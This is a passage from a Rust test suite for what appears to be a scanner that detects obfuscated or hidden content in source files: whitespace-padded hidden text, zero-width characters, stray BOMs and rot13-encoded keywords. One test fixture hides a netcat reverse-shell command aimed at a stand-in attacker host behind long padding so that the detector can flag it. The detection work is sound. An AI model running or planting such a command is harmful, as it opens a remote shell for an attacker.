            !hidden_findings.is_empty(),
            "onload= hidden in non-HTML context should still be flagged"
        );
    }

    #[test]
    fn test_nc_word_boundary_no_false_positive() {
        // "ANC " should NOT trigger the "nc " pattern — it's not standalone netcat
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("seeder.php");
        let mut file = std::fs::File::create(&file_path).unwrap();
        let config = test_obfuscation_config();
        let visible = "'body' => 'On February 11, 1990, a global television audience wa";
        let padding = " ".repeat(config.steganographic_column - visible.len());
        let hidden =
            "s 71 years old. President F.W. de Klerk had unbanned the ANC and ordered release";
        write!(file, "{}{}{}", visible, padding, hidden).unwrap();

        let findings = scan_file(&file_path, &config).unwrap();
        let hidden_findings: Vec<_> = findings
            .iter()
            .filter(|f| f.rule_id == "obfuscation-hidden-content")
            .collect();
        assert!(
            hidden_findings.is_empty(),
            "\"ANC \" should not trigger nc word-boundary pattern"
        );
    }

    #[test]
    fn test_nc_standalone_still_flagged() {
        // Standalone "nc " (netcat) should still be flagged
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("suspicious.sh");
        let mut file = std::fs::File::create(&file_path).unwrap();
        let config = test_obfuscation_config();
        let visible = "echo 'hello'";
        let padding = " ".repeat(config.steganographic_column - visible.len());
        let hidden = "nc -e /bin/sh attacker.com 4444";
        write!(file, "{}{}{}", visible, padding, hidden).unwrap();

        let findings = scan_file(&file_path, &config).unwrap();
        let hidden_findings: Vec<_> = findings
            .iter()
            .filter(|f| f.rule_id == "obfuscation-hidden-content")
            .collect();
        assert!(
            !hidden_findings.is_empty(),
            "standalone 'nc ' (netcat) should still be flagged"
        );
    }

    #[test]
    fn test_blank_line_auto_indent_not_flagged() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("welcome.blade.php");
        let indent = " ".repeat(24);
        std::fs::write(
            &file_path,
            format!("{indent}</g>\n{indent}\n{indent}<g class=\"x\">\n"),
        )
        .unwrap();
        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        assert!(!findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-trailing-whitespace"));

        // Wider than the neighbours' indentation still flags.
        let wide = " ".repeat(40);
        std::fs::write(&file_path, format!("{indent}</g>\n{wide}\n{indent}<g>\n")).unwrap();
        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-trailing-whitespace"));
    }

    #[test]
    fn test_trailing_whitespace_inside_multiline_string_not_flagged() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("ArchiveUserFollowing.php");
        let pad = " ".repeat(24);
        std::fs::write(
            &file_path,
            format!("$q = 'DELETE FROM user_following uf{pad}\n\tWHERE 1 = 1';\n"),
        )
        .unwrap();
        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        assert!(!findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-trailing-whitespace"));

        // Closed string, or an apostrophe in a comment, still flags.
        for line in [
            format!("$q = 'DELETE';{pad}\n"),
            format!("$q = 1; // don't{pad}\n"),
        ] {
            std::fs::write(&file_path, line).unwrap();
            let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
            assert!(findings
                .iter()
                .any(|f| f.rule_id == "obfuscation-trailing-whitespace"));
        }
    }

    #[test]
    fn test_custom_trailing_threshold() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("test.js");
        let mut file = std::fs::File::create(&file_path).unwrap();
        // 15 trailing spaces — below default 20, but above custom 10
        write!(file, "const x = 1;{}", " ".repeat(15)).unwrap();

        // Default config: should NOT flag (15 < 20)
        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        assert!(!findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-trailing-whitespace"));

        // Custom config with lower threshold: SHOULD flag (15 > 10)
        let custom = ObfuscationConfig {
            max_trailing_spaces: 10,
            steganographic_column: 200,
            ..ObfuscationConfig::default()
        };
        let findings = scan_file(&file_path, &custom).unwrap();
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-trailing-whitespace"));
    }

    #[test]
    fn test_detect_zero_width_chars() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("test.js");
        let mut file = std::fs::File::create(&file_path).unwrap();
        // Zero-width space injected into variable name
        write!(file, "const my\u{200B}Var = 'hello';").unwrap();

        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-invisible-chars"));
    }

    #[test]
    fn test_leading_bom_not_flagged() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("AboutAssets.txt");
        std::fs::write(&file_path, "\u{FEFF}Any raw assets\r\nsecond line\r\n").unwrap();

        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        assert!(!findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-invisible-chars"));
    }

    #[test]
    fn test_bom_mid_file_still_flagged() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("test.js");
        // Leading BOM is fine; the one mid-line and the one starting line 2 are not
        std::fs::write(
            &file_path,
            "\u{FEFF}const a = 1;\n\u{FEFF}const b\u{FEFF} = 2;\n",
        )
        .unwrap();

        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        let hits: Vec<_> = findings
            .iter()
            .filter(|f| f.rule_id == "obfuscation-invisible-chars")
            .collect();
        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].line_number, Some(2));
        assert_eq!(hits[0].context_lines.len(), 2);
    }

    #[test]
    fn test_clean_file_no_findings() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("clean.js");
        let mut file = std::fs::File::create(&file_path).unwrap();
        writeln!(file, "const x = 1;").unwrap();
        writeln!(file, "console.log(x);").unwrap();

        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        assert!(findings.is_empty());
    }

    #[test]
    fn test_levenshtein_basic() {
        assert_eq!(levenshtein("kitten", "sitting"), 3);
        assert_eq!(levenshtein("express", "expres"), 1);
        assert_eq!(levenshtein("lodash", "lodash"), 0);
        assert_eq!(levenshtein("", "abc"), 3);
        assert_eq!(levenshtein("abc", ""), 3);
    }

    #[test]
    fn test_rot13_roundtrip() {
        assert_eq!(rot13("eval"), "riny");
        assert_eq!(rot13("riny"), "eval");
        assert_eq!(rot13("system"), "flfgrz");
        assert_eq!(rot13("flfgrz"), "system");
    }

    #[test]
    fn test_is_language() {
        assert!(is_language(Path::new("test.php"), &["php"]));
        assert!(is_language(Path::new("test.PHP"), &["php"]));
        assert!(!is_language(Path::new("test.js"), &["php"]));
        assert!(is_language(Path::new("test.js"), &["js", "ts"]));
    }
}
